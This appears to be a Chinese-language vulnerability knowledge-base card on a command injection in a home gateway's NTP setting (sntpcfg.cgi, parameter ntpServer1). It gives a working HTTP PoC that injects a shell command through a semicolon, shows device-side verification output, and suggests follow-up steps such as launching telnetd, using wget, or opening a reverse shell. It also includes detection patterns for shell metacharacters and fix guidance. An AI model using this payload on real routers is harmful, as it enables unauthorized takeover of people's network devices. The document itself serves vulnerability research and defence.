---
id: iot-gateway-sntpcfg-ntpserver-command-injection-ntpdate
title: 某家庭网关/光猫 NTP 时间设置 sntpcfg.cgi 的 ntpServer 参数命令注入：sntp 经 system 调 /bin/ntpdate，填 ;echo"test">/tmp/test.txt 写文件验证盲 RCE
type: scenario
domain: iot
path: iot
technique: iot-gateway-sntpcfg-ntpserver-command-injection
tags:
- iot
- router
- gateway
- cgi
- command-injection
- ntp
- sntp
- ntpdate
- blind-rce
- firmware
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1478
  verified_at: '2026-12-21T15:56:01+08:00'
  notes: 已对照正文与8张图核对：btnApply 拼接 sntpcfg.cgi（ntpServer1..5、timezone_offset、ntpInterval、sessionKey）与 eval 提交、Burp 请求（timezone_offset=-12.00、ntpServer1=;echo"test">/tmp/test.txt、sessionKey=783489293、Cookie session_id）、正常进程 sntp -w 0 -l 86400 -z 08:00 -s time.windows.com time 与 sh -c /bin/ntpdate time.windows.com time.nist.gov、sntp 中 killall ntpdate 2>/dev/null 与 system 调 /bin/ntpdate、/tmp 落 test.txt、ps 中 3802 行均一致。已修正 PoC：timezone_offset 改为 -12.00（与抓包图一致）、去掉 ps 行尾部原文没有的 &、ls /tmp 补 t.txt。isTValidName 过滤字符与原文 JS 一致。无厂商/型号名入卡；dedup 候选均为不同设备/入口的命令注入，非同链；原文隐式 RCE 为进系统验证，未另行实测。
url: /docs/iot/iot-gateway-sntpcfg-ntpserver-command-injection-ntpdate/
draft: false
kb_aliases:
- NTP 服务命令注入
- sntpcfg.cgi 命令注入
- ntpServer 命令注入
- sntp ntpdate RCE
- 家庭网关 NTP 注入
- IoT NTP RCE
- 时间设定 命令注入
---

## 一句话结论

某类家庭网关/光猫路由器的“时间设定”功能把用户在“其它 NTP 服务器”填的值经 `sntpcfg.cgi?ntpServer1=...` 传给 `sntp` 程序，sntp 内部用 `system()` 执行 `/bin/ntpdate <服务器>` 时未转义；填入 `;echo"test">/tmp/test.txt` 即可用分号追加命令以设备权限执行（隐式回显，靠 /tmp 落文件与进程列表确认）。

## 原理

- **入口与前端**：时间设定页的 `btnApply()` 用字符串拼接生成 `sntpcfg.cgi?ntp_enabled=1&ntpServer1=<值>&ntpServer2=...&ntpServer3=...&ntpServer4=...&ntpServer5=...&timezone_offset=<..>&timezone=<..>&ntpWan=<..>&use_dst=0&ntpInterval=<..>&sessionKey=<sessionKey>` 后 `eval('location="' + loc + '"')` 提交；当下拉选“其它”时，`ntpServerOther1.value` 原样拼入 URL，无任何校验。
- **后端链路**：httpd 对 URL 做 CGI 解析后调用 `sntp` 程序并传入这些参数（正常进程形如 `sntp -w 0 -l 86400 -z 08:00 -s time.windows.com time`）。
- **逆向 sntp（MIPS）**：`getopt` 解析 `u1:a:o:t:z:s:0` 等选项；随后用 `system("killall ntpdate 2>/dev/null")` 清掉干扰进程，再 `system()` 调 `/bin/ntpdate <服务器列表>`（正常表现为 `sh -c /bin/ntpdate time.windows.com time.nist.gov`）。
- **注入点**：NTP 服务器地址直接进入 `system()` 命令行、没有引号包裹和元字符过滤，`;`、`&`、`|`、反引号、`$()` 都能截断并追加命令；响应无回显属“隐式 RCE”。
- **固件修复对照**：较新版本在前端 `isTValidName(name)` 中拦截 `"<>%\^[]`+$\,='#&:;*/{} \t` 等字符（含 `;`、`&`、`$`、反引号），把该注入面关闭。

## 触发条件

- 目标为使用该 sntp/ntpdate 实现的老版本网关/光猫/路由器固件（原文称最新版大多已修复）。
- 已登录管理界面并可访问 `sntpcfg.cgi`（请求需带 `session_id` Cookie 与 URL 里的 `sessionKey` 参数；原文不排除存在未授权情况）。
- “时间设定”允许将 NTP 一~五时间服务器设为“其它”并自定义值。

## 利用步骤

1. 登录管理页，打开“时间设定”，勾选“与因特网时间服务器自动同步”。
2. 第一 NTP 服务器选“其它”，在输入框填 `;echo"test">/tmp/test.txt`，同步间隔等其它字段保持合法（如 3600）。
3. 点“保存/应用”，或直接抓包改 `sntpcfg.cgi` 的 `ntpServer1` 参数重放。
4. 响应为空/无回显是正常的（隐式 RCE）；登录设备 shell `ls /tmp` 看到 `test.txt`，`ps` 里出现 `sntp -w 0 -l 3600 -z -12:00 -s ;echo"test">/tmp/test`（ps 列宽截断）进程即确认命令执行。
5. 将追加命令换成 `telnetd`、`wget` 拉脚本、反弹 shell 等继续利用。

## PoC

前端提交的等价请求（原文 Burp 截图）：

```http
GET /sntpcfg.cgi?ntp_enabled=1&ntpServer1=;echo"test">/tmp/test.txt&ntpServer2=&ntpServer3=&ntpServer4=&ntpServer5=&timezone_offset=-12.00&timezone=International%20Date%20Line%20West&ntpWan=0&use_dst=0&ntpInterval=3600&sessionKey=783489293 HTTP/1.1
Host: 192.168.1.1
Cookie: session_id=...420533412
Connection: close
```

验证（设备侧进程列表与 /tmp）：

```text
3802 admin 1432 S sntp -w 0 -l 3600 -z -12:00 -s ;echo"test">/tmp/test
# ls /tmp
bootupmessages  eponapp.log_0101_000042  t.txt  test.txt
```

正常(NTP 未注入时)对照：

```text
sntp -w 0 -l 86400 -z 08:00 -s time.windows.com time
sh -c /bin/ntpdate time.windows.com time.nist.gov
```

## 变体与关联

- 关联：[[iot-gpon-diag-form-ping-dest-host-command-injection-wget]]、[[iot-gateway-boa-web-ping-exe-cgi-diag-ping-command-injection]]（同为路由器 CGI 参数进 system 的命令注入）、[[iot-socket-cmd-echo-system-command-injection-bash-c-reverse-shell]]（`system("echo %s")` 用 `;`/`|` 截断、无回显时用 bash -c 反弹）。
- 变体：`ntpServer1~5` 任一路都可能进同一命令行；分隔符可换 `&&`、`|`、反引号、`$()`；`timezone`/`ntpInterval` 等同批参数若进同一命令也可尝试（原文未验证）。
- 边界：新版固件前端 `isTValidName()` 过滤特殊字符，且服务端有校验时失效；需登录会话或未授权可达。

## 检测与防御

- 修复：服务端对 NTP 服务器地址做 IP/域名白名单校验（不要只靠前端 `isTValidName`）；调用 ntpdate 时用 argv 数组方式 `execve` 而非拼接 shell 命令。
- 检测：`sntpcfg.cgi` 参数中出现 `;`、`&`、`|`、反引号、`$(`、`>` 等 shell 元字符；进程快照中 sntp/ntpdate 参数带元字符；`/tmp` 出现异常新增文件。
